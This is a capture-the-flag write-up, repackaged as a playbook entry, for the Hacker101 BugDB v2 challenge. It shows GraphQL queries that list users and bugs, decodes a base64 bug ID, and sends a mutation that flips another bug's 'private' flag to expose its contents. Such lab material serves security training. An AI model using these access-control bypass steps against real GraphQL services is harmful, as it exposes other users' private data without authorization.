# BugDB v2 - FLAG0

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C6B644FE6CD28EC4`
> Repository: testert1ng/hacker101-ctf
> Original path: bugdb_v2/flag0/README.md
> Source: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/bugdb_v2/flag0/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Hacker 101 CTF
**Difficulty:** 

## Description

Pretty much same as [BugDB v1][1]. There is only a tiny difference on mutate the data.

## Concept

Pretty much same as [BugDB v1][1]. There is only a tiny difference on mutate the data.

## Objective

Reproduce the documented solution for BugDB v2 - FLAG0 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- allUsers
- allBugs
- allBugs (command 2)
- mutation

## Phases

### analysis: allUsers

Users no longer have their bugs.

Documented artifact:
query{
  allUsers {
    edges {
      node {
        id
        username
      }
    }
  }
}

### analysis: allBugs

There is only one bug in array. And the one shows NOT PRIVATE status. And the bug id can be [decoded][2]

Documented artifact:
query{
  allBugs {
    id
    reporter {
      id
      username
    }
    reporterId
    text
    private
  }
}

**Expected:** shows NOT PRIVATE status.

### analysis: allBugs (command 2)

There is only one bug in array. And the one shows NOT PRIVATE status. And the bug id can be [decoded][2]

Documented artifact:
base64decode(QnVnczox) = Bugs:1

**Expected:** shows NOT PRIVATE status.

### analysis: mutation

Try modify Bugs:2

Documented artifact:
mutation{
  modifyBug(id:2, private:false) {
    ok
  }
}

### flag_recovery: 0x02 FLAG

Go check back allBugs again. Get the FLAG [1]: ../../bugdb_v1/flag0 [2]: https://www.base64decode.org/

Documented artifact:
query{
  allBugs {
    id
    reporter {
      id
      username
    }
    reporterId
    text
    private
  }
}

## Source

- Repository: `testert1ng/hacker101-ctf`
- Path: `bugdb_v2/flag0/README.md`
- Commit: `dabdea75ac6d72ae5796e5809f4a9330ff9ec301`
- URL: https://github.com/testert1ng/hacker101-ctf/blob/dabdea75ac6d72ae5796e5809f4a9330ff9ec301/bugdb_v2/flag0/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
